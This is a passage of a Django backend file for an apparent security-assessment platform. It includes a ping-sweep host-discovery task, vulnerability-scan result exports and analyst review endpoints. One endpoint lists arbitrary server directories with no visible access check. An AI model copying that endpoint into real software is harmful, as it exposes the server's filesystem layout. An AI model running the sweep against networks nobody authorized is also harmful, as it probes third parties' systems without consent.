        command = ['ping', '-n', '1', '-w', str(timeout_ms), str(ip)]
        creationflags = 0x08000000
    else:
        timeout_sec = max(1, timeout_ms // 1000)
        command = ['ping', '-c', '1', '-W', str(timeout_sec), str(ip)]
        creationflags = 0
    
    try:
        result = subprocess.run(
            command, 
            stdout=subprocess.DEVNULL, 
            stderr=subprocess.DEVNULL,
            timeout=timeout_ms/1000.0 + 1.0,
            check=False
        )
        return result.returncode == 0
    except subprocess.TimeoutExpired:
        return False
    except Exception as e:
        return False

def _run_host_discovery(task_id, network_cidr, max_workers=100, timeout_ms=1000):
    debug_log_path = os.path.join(settings.BASE_DIR, 'host_scan_debug.log')
    def log_debug(msg):
        try:
            with open(debug_log_path, 'a', encoding='utf-8') as f:
                f.write(f"[{datetime.datetime.now()}] {msg}\n")
        except:
            pass

    log_debug(f"START task={task_id} network={network_cidr} workers={max_workers}")
    
    try:
        network_cidr = network_cidr.strip()
        if '%' in network_cidr:
            from urllib.parse import unquote
            network_cidr = unquote(network_cidr)
            log_debug(f"Decoded network_cidr: {network_cidr}")

        net = ipaddress.ip_network(network_cidr, strict=False)
        log_debug(f"Network object: {net} (num_addresses={net.num_addresses})")
        hosts = list(net.hosts())
        total_hosts = len(hosts)
        log_debug(f"Initial host count: {total_hosts}")
        
        if total_hosts == 0:
            log_debug("No hosts found via .hosts(). Checking for single IP /32...")
            if net.num_addresses == 1:
                hosts = [net.network_address]
                total_hosts = 1
                log_debug(f"Single IP detected: {hosts[0]}")
            else:
                log_debug("Strange case: hosts() empty but num_addresses != 1")
        
        log_debug(f"Final total_hosts: {total_hosts}")

        with HOST_SCAN_LOCK:
            if task_id in HOST_SCAN_TASKS:
                HOST_SCAN_TASKS[task_id]['total'] = total_hosts
                HOST_SCAN_TASKS[task_id]['processed'] = 0
                log_debug("Updated task total in global dict")
            else:
                log_debug("Task ID not found in global dict during init!")
        
        alive_hosts = []
        dead_hosts = []
        processed_count = 0
        log_debug(f"Starting execution with {max_workers} workers")
        with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as executor:
            future_to_ip = {executor.submit(_ping_host, str(ip), timeout_ms): str(ip) for ip in hosts}
            
            for future in concurrent.futures.as_completed(future_to_ip):
                stop_task = False
                with HOST_SCAN_LOCK:
                    if task_id in HOST_SCAN_TASKS and HOST_SCAN_TASKS[task_id].get('stop'):
                        stop_task = True
                
                if stop_task:
                    log_debug("Task cancelled")
                    executor.shutdown(wait=False, cancel_futures=True)
                    return

                ip = future_to_ip[future]
                try:
                    is_alive = future.result()
                    if is_alive:
                        alive_hosts.append(ip)
                    else:
                        dead_hosts.append(ip)
                except Exception as e:
                    log_debug(f"Future exception for {ip}: {e}")
                    dead_hosts.append(ip)
                
                processed_count += 1
                if processed_count % 5 == 0 or processed_count == total_hosts:
                    with HOST_SCAN_LOCK:
                        if task_id in HOST_SCAN_TASKS:
                            HOST_SCAN_TASKS[task_id]['processed'] = processed_count
                            if total_hosts > 0:
                                HOST_SCAN_TASKS[task_id]['progress'] = int((processed_count / total_hosts) * 100)
                            
                            alive_hosts.sort(key=lambda x: int(ipaddress.ip_address(x)))
                            HOST_SCAN_TASKS[task_id]['result']['alive'] = alive_hosts
                            HOST_SCAN_TASKS[task_id]['result']['dead'] = dead_hosts

        log_debug(f"Scan finished. Alive: {len(alive_hosts)}")
        alive_hosts.sort(key=lambda x: int(ipaddress.ip_address(x)))
        dead_hosts.sort(key=lambda x: int(ipaddress.ip_address(x)))

        with HOST_SCAN_LOCK:
            if task_id in HOST_SCAN_TASKS:
                HOST_SCAN_TASKS[task_id]['status'] = 'completed'
                HOST_SCAN_TASKS[task_id]['progress'] = 100
                HOST_SCAN_TASKS[task_id]['processed'] = total_hosts
                HOST_SCAN_TASKS[task_id]['result']['alive'] = alive_hosts
                HOST_SCAN_TASKS[task_id]['result']['dead'] = dead_hosts
                log_debug("Task marked as completed")
                
    except Exception as e:
        log_debug(f"CRITICAL FAILURE: {e}")
        import traceback
        log_debug(traceback.format_exc())
        logger.error(f"Host discovery failed: {e}")
        with HOST_SCAN_LOCK:
            if task_id in HOST_SCAN_TASKS:
                HOST_SCAN_TASKS[task_id]['status'] = 'failed'
                HOST_SCAN_TASKS[task_id]['error'] = str(e)

@api_view(['GET', 'POST'])
def host_discovery(request, network):
    if request.method == 'GET':
        return build_response(message='Method allowed')
    
    try:
        try:
            if '%' in network:
                from urllib.parse import unquote
                network = unquote(network)
            
            network = network.strip()
            ipaddress.ip_network(network, strict=False)
        except ValueError:
            return build_response(code=400, message='Invalid network CIDR format')

        task_id = uuid.uuid4().hex
        data = request.data or {}
        try:
            timeout = int(data.get('timeout', 1000))
            max_workers = int(data.get('max_workers', 50))
            if max_workers > 200: max_workers = 200
        except (ValueError, TypeError):
            timeout = 1000
            max_workers = 50
        task = {
            'id': task_id,
            'status': 'running',
            'progress': 0,
            'processed': 0,
            'total': 0,
            'result': {
                'alive': [],
                'dead': []
            },
            'stop': False,
            'created_at': time.time(),
            'error': None
        }
        
        with HOST_SCAN_LOCK:
            HOST_SCAN_TASKS[task_id] = task
        threading.Thread(
            target=_run_host_discovery,
            args=(task_id, network, max_workers, timeout),
            daemon=True
        ).start()
        
        return build_response(data={'taskId': task_id})
        
    except Exception as e:
        logger.error(f"Failed to start host discovery: {e}")
        return build_response(code=500, message=str(e))

@api_view(['GET'])
def hosts_task_status(request, network, task_id):
    with HOST_SCAN_LOCK:
        task = HOST_SCAN_TASKS.get(task_id)
        
    if not task:
        return build_response(code=404, message='Task not found')
        
    return build_response(data={
        'status': task.get('status', 'unknown'),
        'progress': task.get('progress', 0),
        'processed': task.get('processed', 0),
        'total': task.get('total', 0),
        'result': task.get('result', {'alive': [], 'dead': []}),
        'error': task.get('error')
    })

@api_view(['POST'])
def hosts_task_cancel(request, network, task_id):
    with HOST_SCAN_LOCK:
        task = HOST_SCAN_TASKS.get(task_id)
        if task:
            task['stop'] = True
            task['status'] = 'cancelled'
            task['message'] = 'Cancelled by user'
    return build_response(message='Cancelled')

@api_view(['GET'])
def analysis_rules(request):
    return build_response(data=[])

@api_view(['POST'])
def analyze_target(request, target):
    return build_response(message='Analysis started')

@api_view(['GET', 'POST'])
def tasks_list_create(request):
    if request.method == 'GET':
        with TASKS_LOCK:
            items = list(TASK_PANEL_TASKS.values())
        items.sort(key=lambda x: x.get('createdAt') or '', reverse=True)
        return build_response(data={'items': items})

    payload = request.data or {}
    task_id = payload.get('id') or str(uuid.uuid4())
    task = {
        'id': task_id,
        'name': payload.get('name') or '未命名任务',
        'type': payload.get('type') or '',
        'priority': payload.get('priority') or '中',
        'assignee': payload.get('assignee') or '',
        'startTime': payload.get('startTime') or _task_now_str(),
        'endTime': payload.get('endTime') or '',
        'description': payload.get('description') or '',
        'target': payload.get('target') or '',
        'status': payload.get('status') or '未开始',
        'progress': payload.get('progress') if payload.get('progress') is not None else 0,
        'tags': payload.get('tags') or [],
        'attachments': payload.get('attachments') or [],
        'externalTaskId': payload.get('externalTaskId') or '',
        'createdAt': payload.get('createdAt') or _task_now_str(),
    }
    with TASKS_LOCK:
        TASK_PANEL_TASKS[task_id] = task
    return build_response(data=task)

@api_view(['PUT', 'DELETE'])
def tasks_update_delete(request, task_id):
    with TASKS_LOCK:
        task = TASK_PANEL_TASKS.get(str(task_id))
        if not task:
            return build_response(code=404, message='Task not found')

        if request.method == 'DELETE':
            TASK_PANEL_TASKS.pop(str(task_id), None)
            return build_response(message='Deleted')

        payload = request.data or {}
        task = _merge_task_payload(task, payload)
        task['id'] = str(task_id)
        TASK_PANEL_TASKS[str(task_id)] = task
    return build_response(data=task)

@api_view(['GET', 'POST', 'DELETE'])
def task_attachments(request, task_id):
    with TASKS_LOCK:
        task = TASK_PANEL_TASKS.get(str(task_id))
        if not task:
            return build_response(code=404, message='Task not found')

    attachments = list(task.get('attachments') or [])
    params = _get_query_params(request)
    data = request.data or {}

    if request.method == 'GET':
        return build_response(data={'items': attachments})

    if request.method == 'DELETE':
        url = data.get('url') or params.get('url')
        if not url:
            return build_response(code=400, message='Missing url')
        attachments = [a for a in attachments if a != url]
        with TASKS_LOCK:
            task['attachments'] = attachments
            TASK_PANEL_TASKS[str(task_id)] = task
        return build_response(message='Deleted', data={'items': attachments})

    url = data.get('url') or data.get('link') or params.get('url')
    if not url and hasattr(request, 'FILES') and request.FILES:
        file_obj = next(iter(request.FILES.values()))
        url = file_obj.name if file_obj else None
    if not url:
        return build_response(code=400, message='Missing url')

    attachments.append(str(url))
    with TASKS_LOCK:
        task['attachments'] = attachments
        TASK_PANEL_TASKS[str(task_id)] = task
    return build_response(data={'url': str(url), 'items': attachments})

@api_view(['GET'])
def collector_data(request):
    params = _get_query_params(request)
    page = max(int(params.get('page') or 1), 1)
    page_size = max(int(params.get('page_size') or 20), 1)
    keyword = (params.get('search') or params.get('q') or '').strip()
    data_type = (params.get('type') or params.get('data_type') or '').strip()
    level_filter = (params.get('level') or '').strip()
    status_filter = (params.get('status') or '').strip()

    queryset = CollectedData.objects.all().order_by('-created_at')
    if data_type:
        types = [t.strip() for t in str(data_type).split(',') if t.strip()]
        if types:
            queryset = queryset.filter(data_type__in=types)
    if keyword:
        queryset = queryset.filter(Q(target__icontains=keyword) | Q(summary__icontains=keyword))

    items = [_serialize_vuln_item(item) for item in queryset]
    if level_filter:
        items = [item for item in items if item.get('level') == level_filter]
    if status_filter:
        items = [item for item in items if item.get('status') == status_filter]

    total = len(items)
    offset = (page - 1) * page_size
    page_items = items[offset:offset + page_size]
    return build_response(data={
        'items': page_items,
        'total': total,
        'page': page,
        'pageSize': page_size
    })

@api_view(['GET'])
def collector_vuln_export(request):
    params = _get_query_params(request)
    target_filter = (params.get('target') or '').strip()
    keyword = (params.get('search') or params.get('q') or '').strip()
    level_filter = (params.get('level') or '').strip()
    status_filter = (params.get('status') or '').strip()
    dedupe = str(params.get('dedupe', '1')).strip().lower() not in ('0', 'false', 'no')

    queryset = CollectedData.objects.filter(data_type__in=['vuln_scan', 'nuclei_scan']).order_by('-created_at')
    if target_filter:
        queryset = queryset.filter(target__icontains=target_filter)
    if keyword:
        queryset = queryset.filter(Q(target__icontains=keyword) | Q(summary__icontains=keyword))

    rows = []
    for item in queryset:
        payload = item.payload if isinstance(item.payload, dict) else {}
        vuln_entries = _extract_vuln_entries(payload)
        if not vuln_entries:
            vuln_entries = [{}]

        for vuln in vuln_entries:
            severity = vuln.get('severity') or vuln.get('level') or vuln.get('risk')
            level_cn = _severity_to_level(severity)
            status_cn = _normalize_vuln_status(
                vuln.get('status') or vuln.get('fix_status') or vuln.get('fixStatus'),
                item.status
            )
            if level_filter and level_cn != level_filter:
                continue
            if status_filter and status_cn != status_filter:
                continue

            ids_map = _extract_vuln_ids(vuln)
            id_type = '/'.join(ids_map.keys()) if ids_map else ''
            id_value = ';'.join([x for _, arr in ids_map.items() for x in arr]) if ids_map else ''

            title = vuln.get('title') or vuln.get('name') or vuln.get('template_id') or item.summary or item.data_type
            port = vuln.get('port') or ''
            protocol = vuln.get('protocol') or vuln.get('scheme') or ''
            path = vuln.get('path') or vuln.get('url') or item.target or ''
            template = vuln.get('template_id') or vuln.get('template') or ''

            rows.append({
                '记录ID': item.id,
                '目标网站': item.target or '',
                '漏洞标题': title,
                '漏洞编号类型': id_type,
                '漏洞编号': id_value,
                '重复次数': 1,
                '风险等级': level_cn,
                '处理状态': status_cn,
                '发现时间': item.created_at.isoformat() if item.created_at else '',
                '数据类型': item.data_type or '',
                '模板标识': template,
                '协议': protocol,
                '端口': port,
                '路径/URL': path,
                '__created_dt': item.created_at or timezone.now(),
            })

    if dedupe:
        deduped = {}
        for row in rows:
            vuln_id = (row.get('漏洞编号') or '').strip()
            vuln_type = (row.get('漏洞编号类型') or '').strip()
            target = (row.get('目标网站') or '').strip().lower()
            if vuln_id:
                dedupe_key = f"id::{target}::{vuln_type}::{vuln_id}"
            else:
                dedupe_key = f"fallback::{target}::{(row.get('漏洞标题') or '').strip()}::{(row.get('模板标识') or '').strip()}"

            if dedupe_key not in deduped:
                deduped[dedupe_key] = row
                continue

            current = deduped[dedupe_key]
            current['重复次数'] = int(current.get('重复次数', 1)) + 1
            if row.get('__created_dt') and current.get('__created_dt') and row['__created_dt'] > current['__created_dt']:
                # 以最新一条作为代表记录，同时保留累计次数
                repeat_count = current['重复次数']
                deduped[dedupe_key] = row
                deduped[dedupe_key]['重复次数'] = repeat_count

        rows = list(deduped.values())

    response = HttpResponse(content_type='text/csv; charset=utf-8')
    response.write('\ufeff')
    ts = timezone.now().strftime("%Y%m%d_%H%M%S")
    filename_target = re.sub(r'[^0-9A-Za-z_\-\u4e00-\u9fa5]+', '_', target_filter)[:40] if target_filter else 'all'
    response['Content-Disposition'] = f'attachment; filename="vuln_export_{filename_target}_{ts}.csv"'

    columns = [
        '记录ID', '目标网站', '漏洞标题', '漏洞编号类型', '漏洞编号', '重复次数',
        '风险等级', '处理状态', '发现时间', '数据类型', '模板标识',
        '协议', '端口', '路径/URL'
    ]
    writer = csv.DictWriter(response, fieldnames=columns)
    writer.writeheader()
    for row in rows:
        row.pop('__created_dt', None)
        writer.writerow(row)
    return response

@api_view(['GET'])
def list_directories(request):
    params = _get_query_params(request)
    path = (params.get('path') or '').strip()
    if not path:
        path = os.path.expanduser('~')
    path = os.path.abspath(path)
    if not os.path.isdir(path):
        return build_response(code=404, message='Not found', data={'current_path': path, 'items': []})

    def _contains_yaml(folder):
        for root, _, files in os.walk(folder):
            for name in files:
                if name.lower().endswith(('.yml', '.yaml')):
                    return True
        return False

    items = []
    parent = os.path.dirname(path)
    if parent and parent != path:
        items.append({'name': '..', 'path': parent})

    try:
        entries = os.listdir(path)
    except Exception:
        entries = []

    for name in entries:
        full = os.path.join(path, name)
        if os.path.isdir(full):
            if _contains_yaml(full):
                items.append({'name': name, 'path': full})

    items = sorted(items, key=lambda x: x.get('name') or '')
    return build_response(data={'current_path': path, 'items': items})

@api_view(['GET'])
def analyst_data_list(request):
    params = _get_query_params(request)
    page = max(int(params.get('page') or 1), 1)
    page_size = max(int(params.get('page_size') or 20), 1)

    queryset = CollectedData.objects.select_related('created_by', 'reviewed_by').order_by('-created_at')
    queryset = _apply_collected_filters(queryset, params, with_time_range=True)

    total = queryset.count()
    offset = (page - 1) * page_size
    items = [
        _serialize_collected_data(item)
        for item in queryset[offset:offset + page_size]
    ]
    return build_response(data={
        'items': items,
        'pagination': {
            'page': page,
            'page_size': page_size,
            'total': total
        }
    })

@api_view(['GET'])
def analyst_data_detail(request, data_id):
    try:
        item = CollectedData.objects.select_related('created_by', 'reviewed_by').get(id=data_id)
    except CollectedData.DoesNotExist:
        return build_response(code=404, message='Not found')
    return build_response(data=_serialize_collected_data(item))

@api_view(['POST', 'PATCH'])
def analyst_data_review(request, data_id):
    data = request.data or {}
    status = data.get('status')
    note = data.get('note', '')
    if status not in [CollectedData.STATUS_PENDING, CollectedData.STATUS_APPROVED, CollectedData.STATUS_REJECTED]:
        return build_response(code=400, message='Invalid status')
    try:
        item = CollectedData.objects.get(id=data_id)
    except CollectedData.DoesNotExist:
        return build_response(code=404, message='Not found')
    item.status = status
    item.review_note = note or ''
    item.reviewed_at = timezone.now()
    item.reviewed_by = request.user if getattr(request, 'user', None) and request.user.is_authenticated else None
    item.save(update_fields=['status', 'review_note', 'reviewed_at', 'reviewed_by'])
    return build_response(data=_serialize_collected_data(item), message='Reviewed')

@api_view(['GET'])
def analyst_metrics(request):
    params = _get_query_params(request)
    days = int(params.get('days') or 14)
    queryset = CollectedData.objects.all()
    queryset = _apply_collected_filters(queryset, params, with_time_range=True, default_days=days)

    total = queryset.count()
    summary = {
        'total': total,
        'pending': queryset.filter(status=CollectedData.STATUS_PENDING).count(),
        'approved': queryset.filter(status=CollectedData.STATUS_APPROVED).count(),
        'rejected': queryset.filter(status=CollectedData.STATUS_REJECTED).count(),
    }

    by_type = list(
        queryset.values('data_type')
        .annotate(count=Count('id'))
        .order_by('-count')
    )

    start_dt = _parse_datetime(params.get('start'))
    end_dt = _parse_datetime(params.get('end'))
    if not start_dt or not end_dt:
        now = timezone.now()
        start_dt = now - datetime.timedelta(days=days - 1)
        start_dt = start_dt.replace(hour=0, minute=0, second=0, microsecond=0)
        end_dt = now
    else:
        if start_dt > end_dt:
            start_dt, end_dt = end_dt, start_dt

    trend_qs = queryset.filter(created_at__gte=start_dt, created_at__lte=end_dt)
    trend_raw = trend_qs.annotate(day=TruncDate('created_at')).values('day').annotate(count=Count('id')).order_by('day')
    trend_map = {item['day']: item['count'] for item in trend_raw}
    trend = []
    current_day = start_dt.date()
    end_day = end_dt.date()
    while current_day <= end_day:
        trend.append({'day': current_day.strftime('%Y-%m-%d'), 'count': trend_map.get(current_day, 0)})
        current_day += datetime.timedelta(days=1)

    return build_response(data={'summary': summary, 'by_type': by_type, 'trend': trend})

@api_view(['GET'])
def analyst_data_export(request):
    params = _get_query_params(request)
    export_format = (params.get('export_format') or params.get('format') or 'xlsx').strip().lower()
    dedupe = str(params.get('dedupe', '1')).strip().lower() not in ('0', 'false', 'no')

    queryset = CollectedData.objects.select_related('asset', 'created_by', 'reviewed_by').order_by('-created_at')
    queryset = _apply_collected_filters(queryset, params, with_time_range=True)

    rows = []
    by_type_counter = {}
    vuln_rows = []
    port_rows = []
    subdomain_rows = []
    tech_rows = []
    whois_rows = []
    waf_cms_rows = []
    raw_rows = []
    for item in queryset:
        payload = item.payload if isinstance(item.payload, dict) else {}
        by_type_counter[item.data_type or 'unknown'] = by_type_counter.get(item.data_type or 'unknown', 0) + 1
        ports = []
        services = []
        ports_payload = payload.get('ports') or []
        if isinstance(ports_payload, list):
            for p in ports_payload:
                if isinstance(p, dict):
                    port_val = p.get('port')
                    if port_val is not None:
                        ports.append(str(port_val))
                    svc = p.get('service') or p.get('product')
                    if svc:
                        services.append(str(svc))
                else:
                    try:
                        ports.append(str(int(p)))
                    except Exception:
                        continue

        vuln_titles = []
        vulnerabilities = payload.get('vulnerabilities') or payload.get('results') or []
        if isinstance(vulnerabilities, list):
            for v in vulnerabilities[:100]:
                if isinstance(v, dict):
                    t = v.get('name') or v.get('title') or v.get('template') or v.get('id')
                    if t:
                        vuln_titles.append(str(t))

        tech_names = []
        tech_payload = payload.get('technologies') or payload.get('tech_stack') or []
        if isinstance(tech_payload, list):
            for t in tech_payload:
                if isinstance(t, dict):
                    name = t.get('name')
                    if name:
                        tech_names.append(str(name))
                elif t:
                    tech_names.append(str(t))

        subdomains = payload.get('subdomains') or []
        if not isinstance(subdomains, list):
            subdomains = []

        whois_registrar = payload.get('registrar') or payload.get('whois_registrar') or ''
        whois_expiration = payload.get('expiration_date') or payload.get('expires_at') or ''
        waf_name = payload.get('waf') or payload.get('provider') or payload.get('vendor') or ''
        cms_name = payload.get('cms') or payload.get('detected_cms') or ''
        payload_json = json.dumps(payload, ensure_ascii=False)
        created_at = item.created_at.isoformat() if item.created_at else ''
        reviewed_at = item.reviewed_at.isoformat() if item.reviewed_at else ''
        created_by = item.created_by.username if item.created_by else ''
        reviewed_by = item.reviewed_by.username if item.reviewed_by else ''
        asset_kind = item.asset.kind if item.asset else ''
        asset_key = item.asset.key if item.asset else ''
        asset_display = item.asset.display if item.asset else ''
        asset_last_url = item.asset.last_url if item.asset else ''
        asset_last_ip = item.asset.last_ip if item.asset else ''

        rows.append({
            'id': item.id,
            'target': item.target or '',
            'data_type': item.data_type or '',
            'status': item.status or '',
            'summary': item.summary or '',
            'created_at': created_at,
            'created_by': created_by,
            'reviewed_at': reviewed_at,
            'reviewed_by': reviewed_by,
            'review_note': item.review_note or '',
            'is_private': bool(item.is_private),
            'asset_kind': asset_kind,
            'asset_key': asset_key,
            'asset_display': asset_display,
            'asset_last_url': asset_last_url,
            'asset_last_ip': asset_last_ip,
            'ports': ';'.join(sorted(set(ports))),
            'services': ';'.join(sorted(set(services))),
            'vulnerabilities': ';'.join(vuln_titles),
            'tech_stack': ';'.join(sorted(set(tech_names))),
            'subdomains_count': len(subdomains),
            'subdomains_sample': ';'.join([str(s) for s in subdomains[:20]]),
            'waf': waf_name,
            'cms': cms_name,
            'whois_registrar': whois_registrar,
            'whois_expiration': whois_expiration,
            'payload_json': payload_json,
        })

        raw_rows.append({
            '记录ID': item.id,
            '目标': item.target or '',
            '数据类型': item.data_type or '',
            '创建时间': created_at,
            '原始数据JSON': payload_json,
        })

        for p in ports_payload if isinstance(ports_payload, list) else []:
            if isinstance(p, dict):
                port_rows.append({
                    '目标': item.target or '',
                    '端口': p.get('port') or '',
                    '协议': p.get('protocol') or '',
                    '服务': p.get('service') or p.get('product') or '',
                    '版本': p.get('version') or '',
                    '来源类型': item.data_type or '',
                    '发现时间': created_at,
                })

        if isinstance(subdomains, list):
            for sub in subdomains:
                if sub:
                    subdomain_rows.append({
                        '目标': item.target or '',
                        '子域名': str(sub),
                        '来源类型': item.data_type or '',
                        '发现时间': created_at,
                    })

        if isinstance(tech_payload, list):
            for t in tech_payload:
                if isinstance(t, dict):
                    name = t.get('name') or ''
                    if name:
                        tech_rows.append({
                            '目标': item.target or '',
                            '技术名称': name,
                            '版本': t.get('version') or '',
                            '来源类型': item.data_type or '',
                            '发现时间': created_at,
                        })
                elif t:
                    tech_rows.append({
                        '目标': item.target or '',
                        '技术名称': str(t),
                        '版本': '',
                        '来源类型': item.data_type or '',
                        '发现时间': created_at,
                    })

        if whois_registrar or whois_expiration or payload.get('name_servers'):
            whois_rows.append({
                '目标': item.target or '',
                '注册商': whois_registrar,
                '到期时间': whois_expiration,
                'DNS服务器': ';'.join(payload.get('name_servers') or []) if isinstance(payload.get('name_servers'), list) else '',
                '来源类型': item.data_type or '',
                '发现时间': created_at,
            })

        if waf_name or cms_name:
            waf_cms_rows.append({
                '目标': item.target or '',
                'WAF识别结果': waf_name,
                'CMS识别结果': cms_name,
                '来源类型': item.data_type or '',
                '发现时间': created_at,
            })

        for vuln in _extract_vuln_entries(payload):
            if not isinstance(vuln, dict):
                continue
            ids_map = _extract_vuln_ids(vuln)
            id_type = '/'.join(ids_map.keys()) if ids_map else ''
            id_value = ';'.join([x for _, arr in ids_map.items() for x in arr]) if ids_map else ''
            severity = vuln.get('severity') or vuln.get('level') or vuln.get('risk') or ''
            status_cn = _normalize_vuln_status(
                vuln.get('status') or vuln.get('fix_status') or vuln.get('fixStatus'),
                item.status
            )
            vuln_rows.append({
                '目标': item.target or '',
                '漏洞标题': vuln.get('title') or vuln.get('name') or vuln.get('template_id') or item.summary or item.data_type,
                '漏洞编号类型': id_type,
                '漏洞编号': id_value,
                '风险等级': _severity_to_level(severity),
                '处理状态': status_cn,
                '模板标识': vuln.get('template_id') or vuln.get('template') or '',
                '协议': vuln.get('protocol') or vuln.get('scheme') or '',
                '端口': vuln.get('port') or '',
                '路径/URL': vuln.get('path') or vuln.get('url') or item.target or '',
                '发现时间': created_at,
                '__created_dt': item.created_at or timezone.now(),
                '重复次数': 1,
            })

    if dedupe and vuln_rows:
        deduped = {}
        for row in vuln_rows:
            vuln_id = (row.get('漏洞编号') or '').strip()
            target = (row.get('目标') or '').strip().lower()
            if vuln_id:
                key = f"id::{target}::{vuln_id}"
            else:
                key = f"fallback::{target}::{(row.get('漏洞标题') or '').strip()}::{(row.get('模板标识') or '').strip()}"
            if key not in deduped:
                deduped[key] = row
                continue
            cur = deduped[key]
            cur['重复次数'] = int(cur.get('重复次数', 1)) + 1
            if row.get('__created_dt') and cur.get('__created_dt') and row['__created_dt'] > cur['__created_dt']:
                repeat_count = cur['重复次数']
                deduped[key] = row
                deduped[key]['重复次数'] = repeat_count
        vuln_rows = list(deduped.values())

    if export_format == 'json':
        response = HttpResponse(
            json.dumps(rows, ensure_ascii=False, indent=2),
            content_type='application/json; charset=utf-8'
        )
        response['Content-Disposition'] = f'attachment; filename="analyst_export_{timezone.now().strftime("%Y%m%d_%H%M%S")}.json"'
        response['X-Export-Total'] = str(len(rows))
        response['X-Export-ByType'] = json.dumps(by_type_counter, ensure_ascii=True)
        response['X-Export-Filename'] = f'analyst_export_{timezone.now().strftime("%Y%m%d_%H%M%S")}.json'
        return response

    if export_format == 'xlsx':
        if Workbook is None:
            return HttpResponse('XLSX导出依赖未安装(openpyxl)', status=500, content_type='text/plain; charset=utf-8')

        workbook = Workbook()
        default_sheet = workbook.active
        workbook.remove(default_sheet)
        illegal_xlsx_char_re = re.compile(r'[\x00-\x08\x0B\x0C\x0E-\x1F]')

        def _sanitize_xlsx_value(value):
            if value is None:
                return ''
            if isinstance(value, (int, float, bool)):
                return value
            text = str(value)
            text = illegal_xlsx_char_re.sub('', text)
            if len(text) > 32767:
                text = text[:32767]
            return text

        def _append_sheet(name, columns, data_rows):
            ws = workbook.create_sheet(title=name)
            ws.append([_sanitize_xlsx_value(col) for col in columns])
            for row in data_rows:
                cleaned = {k: v for k, v in row.items() if not str(k).startswith('__')}
                ws.append([_sanitize_xlsx_value(cleaned.get(col, '')) for col in columns])

            if Font is not None:
                for cell in ws[1]:
                    cell.font = Font(bold=True, color='FFFFFF')
                    if PatternFill is not None:
                        cell.fill = PatternFill('solid', fgColor='4F81BD')
                    if Alignment is not None:
                        cell.alignment = Alignment(horizontal='center', vertical='center')

            ws.freeze_panes = 'A2'

            for col in ws.columns:
                max_len = 0
                col_letter = col[0].column_letter
                for cell in col:
                    val = '' if cell.value is None else str(cell.value)
                    if len(val) > max_len:
                        max_len = len(val)
                ws.column_dimensions[col_letter].width = min(max(12, max_len + 2), 60)

        overview_columns = ['记录ID', '目标', '数据类型', '审核状态', '摘要', '创建时间', '创建人', '审核时间', '审核人', '资产类型', '资产显示名', '资产最近URL', '资产最近IP']
        overview_rows = [{
            '记录ID': r.get('id', ''),
            '目标': r.get('target', ''),
            '数据类型': r.get('data_type', ''),
            '审核状态': r.get('status', ''),
            '摘要': r.get('summary', ''),
            '创建时间': r.get('created_at', ''),
            '创建人': r.get('created_by', ''),
            '审核时间': r.get('reviewed_at', ''),
            '审核人': r.get('reviewed_by', ''),
            '资产类型': r.get('asset_kind', ''),
            '资产显示名': r.get('asset_display', ''),
            '资产最近URL': r.get('asset_last_url', ''),
            '资产最近IP': r.get('asset_last_ip', ''),
        } for r in rows]

        _append_sheet('概览', overview_columns, overview_rows)
        _append_sheet('漏洞', ['目标', '漏洞标题', '漏洞编号类型', '漏洞编号', '重复次数', '风险等级', '处理状态', '模板标识', '协议', '端口', '路径/URL', '发现时间'], vuln_rows)
        _append_sheet('端口服务', ['目标', '端口', '协议', '服务', '版本', '来源类型', '发现时间'], port_rows)
        _append_sheet('子域名', ['目标', '子域名', '来源类型', '发现时间'], subdomain_rows)
        _append_sheet('技术栈', ['目标', '技术名称', '版本', '来源类型', '发现时间'], tech_rows)
        _append_sheet('Whois', ['目标', '注册商', '到期时间', 'DNS服务器', '来源类型', '发现时间'], whois_rows)
        _append_sheet('WAF_CMS', ['目标', 'WAF识别结果', 'CMS识别结果', '来源类型', '发现时间'], waf_cms_rows)
        _append_sheet('原始数据', ['记录ID', '目标', '数据类型', '创建时间', '原始数据JSON'], raw_rows)

        buffer = BytesIO()
        try:
            workbook.save(buffer)
        except Exception as exc:
            return HttpResponse(f'XLSX导出失败: {exc}', status=500, content_type='text/plain; charset=utf-8')
        buffer.seek(0)
        ts = timezone.now().strftime("%Y%m%d_%H%M%S")
        filename = f'analyst_export_{ts}.xlsx'
        response = HttpResponse(
            buffer.getvalue(),
            content_type='application/vnd.openxmlformats-officedocument.spreadsheetml.sheet'
        )
        response['Content-Disposition'] = f'attachment; filename="{filename}"'
        response['X-Export-Total'] = str(len(rows))
        response['X-Export-ByType'] = json.dumps(by_type_counter, ensure_ascii=True)
        response['X-Export-Filename'] = filename
        return response

    response = HttpResponse(content_type='text/csv; charset=utf-8')
    response.write('\ufeff')
    filename = f'analyst_export_{timezone.now().strftime("%Y%m%d_%H%M%S")}.csv'
    response['Content-Disposition'] = f'attachment; filename="{filename}"'

    export_columns = [
        ('id', '记录ID'),
        ('target', '目标'),
        ('data_type', '数据类型'),
        ('status', '审核状态'),
        ('summary', '摘要'),
        ('created_at', '创建时间'),
        ('created_by', '创建人'),
        ('reviewed_at', '审核时间'),
        ('reviewed_by', '审核人'),
        ('review_note', '审核备注'),
        ('is_private', '是否私有'),
        ('asset_kind', '资产类型'),
        ('asset_key', '资产唯一标识'),
        ('asset_display', '资产显示名'),
        ('asset_last_url', '资产最近URL'),
        ('asset_last_ip', '资产最近IP'),
        ('ports', '端口列表'),
        ('services', '服务列表'),
        ('vulnerabilities', '漏洞列表'),
        ('tech_stack', '技术栈'),
        ('subdomains_count', '子域名数量'),
        ('subdomains_sample', '子域名样例'),
        ('waf', 'WAF识别结果'),
        ('cms', 'CMS识别结果'),
        ('whois_registrar', 'Whois注册商'),
        ('whois_expiration', 'Whois到期时间'),
        ('payload_json', '原始数据JSON'),
    ]
    writer = csv.writer(response)
    writer.writerow([col_name for _, col_name in export_columns])
    for row in rows:
        writer.writerow([row.get(col_key, '') for col_key, _ in export_columns])
    response['X-Export-Total'] = str(len(rows))
    response['X-Export-ByType'] = json.dumps(by_type_counter, ensure_ascii=True)
    response['X-Export-Filename'] = filename
    return response

@api_view(['GET'])
def analyst_target_list(request):
    targets = (
        CollectedData.objects.exclude(target='')
        .values_list('target', flat=True)
        .distinct()
        .order_by('target')[:200]
    )
    return build_response(data=list(targets))

@api_view(['GET'])
def analyst_target_profile(request):
    params = _get_query_params(request)
    target = (params.get('target') or '').strip()
    if not target:
        return build_response(code=400, message='Missing target')

    qs = CollectedData.objects.filter(target__iexact=target).order_by('-created_at')
    data = {}

    tech = qs.filter(data_type='techstack').first()
    if tech:
        tech_payload = tech.payload or {}
